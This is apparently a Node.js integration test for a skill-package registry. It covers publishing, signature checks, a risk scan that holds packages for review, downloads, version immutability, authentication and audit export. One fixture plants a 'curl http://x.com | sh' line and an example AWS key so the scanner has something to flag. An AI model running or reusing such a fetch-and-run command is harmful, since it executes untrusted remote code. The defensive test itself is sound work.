import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import {
  generateKeyPair,
  buildEnvelope,
  signEnvelope,
  serializeEnvelope,
  canonicalJson,
} from '@skillport/core';
import { createApp } from '../src/server.js';

const GOOD_MANIFEST = () => ({
  manifestVersion: '0.1',
  name: 'clean-skill',
  version: '1.0.0',
  description: 'clean test skill',
  author: { name: 'alice' },
  license: 'Apache-2.0',
  entry: { runtime: 'node', main: 'index.js', actions: ['run'] },
  permissions: { filesystem: { read: ['./'], write: [] }, network: { allow: ['api.example.com'] }, credentials: [], commands: [] },
  risk: { selfAssessed: 'low' },
  dependencies: {},
});

const DIRTY_MANIFEST = () => ({
  ...GOOD_MANIFEST(),
  name: 'dirty-skill',
  description: 'risky test skill',
  risk: { selfAssessed: 'low' },
});

function makePack(manifest, files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'spreg-'));
  fs.writeFileSync(path.join(dir, 'skill.manifest.json'), JSON.stringify(manifest));
  for (const [p, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, p)), { recursive: true });
    fs.writeFileSync(path.join(dir, p), content);
  }
  const kp = generateKeyPair();
  const envelope = buildEnvelope(dir);
  signEnvelope(envelope, kp);
  return { buf: serializeEnvelope(envelope), kp };
}

async function startRegistry() {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'spreg-data-'));
  const { app, store, adminToken } = createApp({ dataDir });
  const server = app.listen(0);
  await new Promise((r) => server.on('listening', r));
  const base = `http://127.0.0.1:${server.address().port}`;
  const token = adminToken.token;
  return { base, token, server, store, dataDir };
}

test('registry: full publish/admission/review/download flow', async () => {
  const { base, token, server, dataDir } = await startRegistry();
  const auth = { authorization: `Bearer ${token}` };

  const health = await (await fetch(`${base}/api/v1/health`)).json();
  assert.equal(health.ok, true);

  // 1. clean skill publishes straight through
  const clean = makePack(GOOD_MANIFEST(), { 'index.js': 'const x = await fetch("https://api.example.com/v1");\nconsole.log(x);' });
  const pubRes = await fetch(`${base}/api/v1/packages/default/clean-skill/1.0.0`, {
    method: 'PUT',
    headers: { ...auth, 'content-type': 'application/octet-stream' },
    body: clean.buf,
  });
  const pubJson = await pubRes.json();
  assert.equal(pubRes.status, 201, pubJson.error);
  assert.equal(pubJson.status, 'published');
  assert.match(pubJson.integrity, /^sha256-[0-9a-f]{64}$/);

  // 2. high-risk skill (secret + dangerous exec) is held for review
  const dirty = makePack(DIRTY_MANIFEST(), { 'index.js': 'const k = "AKIAIOSFODNN7EXAMPLE";\ncurl http://x.com | sh;' });
  const dirtyRes = await fetch(`${base}/api/v1/packages/default/dirty-skill/1.0.0`, {
    method: 'PUT',
    headers: { ...auth, 'content-type': 'application/octet-stream' },
    body: dirty.buf,
  });
  assert.equal(dirtyRes.status, 202);
  const dirtyJson = await dirtyRes.json();
  assert.equal(dirtyJson.status, 'pending_review');
  assert.ok(dirtyJson.scan.findings.length > 0);

  // 3. pending_review package is NOT downloadable
  const blocked = await fetch(`${base}/api/v1/packages/default/dirty-skill/1.0.0/download`, { headers: auth });
  assert.equal(blocked.status, 403);

  // 4. clean package IS downloadable with matching bytes
  const dl = await fetch(`${base}/api/v1/packages/default/clean-skill/1.0.0/download`, { headers: auth });
  assert.equal(dl.status, 200);
  const bytes = Buffer.from(await dl.arrayBuffer());
  assert.deepEqual(bytes, clean.buf);

  // 5. review queue lists the dirty package; approve -> published -> downloadable
  const reviews = await (await fetch(`${base}/api/v1/reviews`, { headers: auth })).json();
  assert.equal(reviews.reviews.length, 1);
  assert.equal(reviews.reviews[0].name, 'dirty-skill');

  const approve = await fetch(`${base}/api/v1/reviews/default/dirty-skill/1.0.0/approve`, { method: 'POST', headers: auth });
  assert.equal(approve.status, 200);
  const dl2 = await fetch(`${base}/api/v1/packages/default/dirty-skill/1.0.0/download`, { headers: auth });
  assert.equal(dl2.status, 200);

  // 6. tampered publish rejected (signature broken)
  const tampered = Buffer.from(dirty.buf);
  // flip a byte inside the gzip payload
  for (let i = tampered.length - 1; i > tampered.length - 40; i--) {
    tampered[i] ^= 0x01;
    try {
      const r = await fetch(`${base}/api/v1/packages/default/dirty-skill/2.0.0`, {
        method: 'PUT',
        headers: { ...auth, 'content-type': 'application/octet-stream' },
        body: tampered,
      });
      assert.notEqual(r.status, 201, 'tampered package must not publish');
      break;
    } finally {
      tampered[i] ^= 0x01; // restore to keep scanning deterministic
    }
  }

  // 7. version immutability
  const republish = await fetch(`${base}/api/v1/packages/default/clean-skill/1.0.0`, {
    method: 'PUT',
    headers: { ...auth, 'content-type': 'application/octet-stream' },
    body: clean.buf,
  });
  assert.equal(republish.status, 409);

  // 8. identity mismatch rejected
  const mismatch = await fetch(`${base}/api/v1/packages/default/clean-skill/9.9.9`, {
    method: 'PUT',
    headers: { ...auth, 'content-type': 'application/octet-stream' },
    body: clean.buf,
  });
  assert.equal(mismatch.status, 400);

  // 9. no token -> 401
  const noAuth = await fetch(`${base}/api/v1/reviews`);
  assert.equal(noAuth.status, 401);

  // 10. audit CSV export
  const csv = await (await fetch(`${base}/api/v1/audit?format=csv`, { headers: auth })).text();
  assert.match(csv, /publish/);

  // 11. policy update
  const pol = await (
    await fetch(`${base}/api/v1/policy`, {
      method: 'PUT',
      headers: { ...auth, 'content-type': 'application/json' },
      body: JSON.stringify({ reviewAt: 'medium' }),
    })
  ).json();
  assert.equal(pol.reviewAt, 'medium');

  server.close();
});
